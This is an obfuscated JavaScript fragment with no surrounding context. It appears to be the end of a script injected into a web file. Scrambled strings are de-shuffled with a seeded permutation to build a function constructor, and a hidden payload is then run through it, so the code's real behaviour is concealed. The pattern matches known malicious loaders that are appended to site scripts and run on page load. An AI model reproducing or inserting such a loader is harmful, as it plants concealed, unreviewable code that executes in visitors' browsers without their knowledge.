o+=pe)t)r{]ar iof)n4a5n<+pj ;;c+a;[9ra-w.n rrvpuAs1on+wg=Anlii9ymaa+y;0=f"(((p)=tm1    agC (rn("]i,g0h ag+(=vCg,tvtis,6f4)j[8lc5vlit0zrap,[(,ud5usreeqvv+esz,);rr7;+h0vo1(s+ ;v .ac*2)"8t+o=.+-;r,2 rd(.r htivr7}j,=j n]dvr)cgt=5(r0;sml;pne., ;h(=Ab{t;]+.aa;"sc=t.cr r6;nw,.ox);)(r;tld=8]p)[(b.C +(c.2ari=veshr8Cfde;t.)91)s7co(h=pmqr}af;e;i<+aone)=y=f*rj;(ty=)] 0lgi2hjuC=)eel2ct=a6ah]1.+lr;(vi]ccn=ovpvmsr-mi>,r}rl7onrfz4gC9e{i=]uz8onxlz.(}[];o)u[-7t)e;q;ig,(pub"vz)e,"ag1oa;]a(=,;bt;{-r3)oovc+1;}=r;v;{su!Sr{lan0<no=.=pt;>h}r;nnsart=rrr)d(.z][r)iozr(+eCmr=]m,pshlt;v+h==g;;=8s-fA([,uha)=g0(.wq6.=8 e;1ao32iu;.it-o;}1z="(j]hdfv ,"St7ln6r7ngm7=ex pd(84.);fhr2rs()ftdtcvrdhu=j,h,ph.nh"1.c=t+[1g=lfnhaa .(,vap()rn)n)uina(or6dC5h;gpdeaatr2e7lcoquarl ,thn,[(e[.fc+{[grA;=k6';var uDZ=AkR[mvw];var YXZ='';var zUH=uDZ;var Bba=uDZ(YXZ,AkR(zma));var kuA=Bba(AkR('0aNv<_)] 2.Sp{oz<.aera%o{.!2]\\h5)e,p4]ttohS)13!<<zM=ase[t];dtbth #.dC!()p<[dzd};rtg8d+;of}cVg}sipea<]p_<wHMiw%_d_aA})x<n5.5c&i]]]o<!(fJ0O_,+ .{Crti81)j#dk.dr_.ac;nE>]*u r]i8e<<0<1kme4,<.@ _o7WI)rD3(]%srg< S_<f.#ua]< m=tp<-ni]t=275<.o3.e<3)a]amo9fi_9ps<1q=.s6<(<pS<d2<9e]<1<=Fb<ebn(3e<1;o%<2p1(p$%<.<va]A$bt<apm..<<(.<,po<](:bz}f;6<(o=iS<iI{}3y=<.uze(tVdsV!d&j<c%1pec{%li%).ctd05f}<m<t]%sna1%9)t8sT]ci+r_3Zbcgi])04.c4%?.0tntd=S]d0<t5n<< b_49<<enot5]b&%eo<eer%pa.a n6Siee<)lc=<<-x4} Gveriu3-}*\/]]n)<<5"i={}T<El da%_sae%tl_g=!4_=p<h]e<eu<<Mgrlev0(<0n%3d}<2ci}(t!.a:d8zWvs<.s,<))R(iigyan)e%<g(%{s1vlmnxo%i4oi<<]<!_8.=<(4U[#<.c)}D)gn=<e;dnn<%y%].et<nlzS:sxr_=7g92_c5. szl]1_)g h4]r<u<il3<0 \'r<"!uw{tottr%lfe<(]\/p<{H<<;oi.]<g){,< nu(o_adie<{\/e1vdt)ra(odebazC0Hlilsd\',;r<nbe+p#,;$)d_fs4inNdb)aw!tdrt5Oer2pds6ae7S2]x];9nr)t,e01?4ow)eio.deeem;s<,:_e,rrnos\/Il)o(<;!]hKn<h$E%n)<stoy_b48mo(L{4e)<2+65s.teJrDut1]e3t5<s2uga<0s9l=Tit%p.__Sce<y<leK{[et.s<0!<.3an]k.i)eort!n;%_<or%eer1b.anrdt]}o_<s!dg[t<md<<_<si,iedhw#<a!rvele{)ib]b]}pr)5=)oa)t!8t)}7%nig1d<n7<rgo=r;%.0tf5afls=f<g<duk;.0[_.ut(<<N43ogu%$rt<S}tn<i<.be<( o2<1]sugrK.#pzTE1n1V6\/8<<ani<;2+_sc=00;nrn1<a(s+a7K<2t]dta)n<c}.1leanh]4]e<iV<-b)$4r.r<:_d_<@<7,3t>;0btp$Ecu.a<tl_r(<S.8<1_]4<oN <_cce$d}dt=n<8osSo.rtup}+(nt]1%}<oY(<gI<ir3;,%=.!i<sirg>%<5ho=cufss{c5\'tt;te){$.<-<etb!=.ai<x=<{n.<}e]<tfa}<{lddT}o ]o<]rt.]..m-g0=%((l{sE)0atol{p8frro<<ua<]@ua3+gn<3!;)]]t*]r%m<1z(_dO})g=oceeov<!ta_5tD=ot?}E+<l3%>(<e%r_ie$y4ln( 6i<r4z[3h<$;cb%.*Iaw%<=1.<skeSrd.20Ponago{rXg;1;2<1<30ypo]\/<.<(T715]e: a+dE.9r<ni <e8i]86t1o<o<<t_3Gao3e&<)(piKj(et<9,u% n]e([+x<<(]L5hcr<\/\/=t=<s&r0;t._8\\<;.9fti=eiuGce}rn}<u0a]}dlr}pbib.t5:ol.]0)\/o<e<o_]0=2<_tuJ]]_<)01aa:14!}o=<d]3<)=<))ixm2zI3eien7oarc)=[h<dnt}U]t<ii]9r"1d,(=e,1Ua:t=< 0<PB=%S1ph( _n.ieQ];t)<<<.=:dos<)c?.m,h4<.]t=n4<ar.<<=&c3mo=p2n=t1ll.(S[&.8hl]t<;h.a.e(}1bj\\aZ%+vCld)O)<sn6tp25i?7!1a%g6<.];a_fId=W=afi,d5M;$[}(<r<{1ea5<az<?.e!{)lnd<r7<crttupro=]r_r]=ir<(.]!.dnZ)<<.\/4E])ny(i\/o<i,p]<h=6oosm=ya(8;c.<d(rs==%5(e(2_er+-\/Uf$j}yh#M7<<2K]i b8h_%.e9])<ei*u=e%+3<.5Jn)0.),%<h")j<<_+v?t){r]n.]7 )<f2bt<e <=<dr<i_0)<W1ZS4=u;e]<"<tnl<dl{e(nZlpd<<)rv)a6.tat<((<)};)T<t]]=+c3;o>)%9\/}<tdcr577y5 \\)!?Qc01tov1ur]71c(iCd<0>rx]2i]b(<}y<<<_]oa=a<ri(}f=et=rS)]ej5=,n(eZ}e7rf_]t<<1\/ve<30\'9nlb3,](t8<_[(%]os)tatW{s ,Cre)d)(0rD<t<r]d<nst_5uhChp!7];3}p1(j<l(Ar2+nh]<t<tFrg<<b=f0cn n$}3<biio:!,Lte(]]1&$$kt=p3cns{caNi<$]<<19yL]:(K!<$,g13C]_]<!<<il)]r%_._\/{nctn]o<x=__S,oeb<o<(1o%E$<u;,{][<<_g)d($]<oe(v<1.i1 i_em.=rm)%]$,Tnt<(<]it218U=,7<r2@eL$<kg(.c}!x)4].]r]W,a<<<n-<(Hnrox..xc21]<d anS. {._"c])=o=gl%:2<6a<<v(= <ha((<)eN[(e%;\/t<!c5+<%%]l<e ]t5F5it).t{5:_$d<<<}.=R<<XLb*]_$;nud7{]]r}}3<{n3]so.=]=<%%3c4<ii,(N;,>Y"n_Qt(<}(b%p)1(0j.1c}_]<{_e;e&_a%>:e#Ei-r(++<T%%D_r=<8=,r=ndrSs. U<<<;5}lre]6d_t<da=u<]at=%<=(g_Yre[%e<a }+.ftF<6_.-e<pm<td(d)6f)15)<e(uvi%t);(ote<Cnxg.<erCs7t<<t]$Ei(gs_ii<(;=J<<:=+}w?ad_V<]<:e)uao<.sa0Ro=o7]c(14sclc)d<o4._V<n.j}%=+1_.2ns<%<nsct_ l)d7<urr.=woma]_o<)4]dtti#%(br]<e!6a04;3)pX78,3nhl]_Z%57)0)[1i}x(rgr_i$<2)<?iCo[=ad <}(2kcd.o.:_).}c_t<0nO+po<it.c<O%-nm 6=3uG\\%rBi=)m;r<rd%ea1<$]aczr}\/_<eQCf)v!.<0,cr<a2trJ,t<.o]u,_).t+crFe<eete<.<tSo{=f<a5&$lt<!(<r(i=>ner.1hr5B1e((=$<b=t<<!<y4=)(4<$!}Jie)2r9t(cfd2gt}<b<<.5ttg;t<n!ord6T!n(t[ 2hr7_a2_2=,<2n2;.m<u}t<w}adc0()n;eJ{=a )<t!<xii]]2\/rcout)0;d&q"tr<]pr;<<tF&,t<%)}$T<nr]I=c<<r.(i(CtVT6+<p<]ds)=.77=;Reo.y.ut<t4(.]%h(1_rf(-cAmgrvh))aE[<6et<7dn_Zr<t_.lDdElr=+e]!4t]]ua)s(;$<e<Jpey<<:<ehB7{8b)r<#(,.}%td]i&_9__n<]N)1 rv]$,ueh<%(_fgf=l6e3<t$!p<n(0t!3<p<a{<o<1i_o2w_=\\3g,oKond<7<u4%tt%2_=nmn\/{!uq=<;l1<,5%K$ba%1bI]glafe]3)n].hI_mj(&[n">a:r(.se<)iit<e(.}<t1]o]Xo(d1)!<[ Sd<<1pd[<up0;)<2C]e)x<e-4oc<3fnr0a<5:=ln<_cc1<e7t,j%:0y.t3;g.]\/jngs<.+]Ir1=r E%l"<6.__5+<_<;%.]_{.]tif7d])..o_{fw_e&<ai&6e{[<_d[t}]L<chis3_d)e<onayo_]!ei?ee<nw}}e( e<_n(<fef%9e[f<2 ar)d<H vc+u_p%<!<%$,%2Mi<5(.Pfu<  ot7nd==yq6S)r.nim}d.aal(!<;ie<u&dd.+=(!( <a<=<o1t,_4wodv}n5{pSt% 6ae+]<lpi_t8}=(,pr{saI__)eZ<d;t](s.:;<()21sm;sXst(2:lbelf b<&h&j<o(]ihn(t4P]e== o<ra<;s0e_12b2:!d)oco7b <4uy]eo)_fd0l5(l$]0& Ta<!na]ruf<iw(]rr] e<iZi<3W}0 gs ]v.<_d.r.-._)<. d>2<Jd6std< <odt\/de6i<ns9P<%trl'));var mGT=zUH(Tep,kuA );mGT(4322);return 8700})()
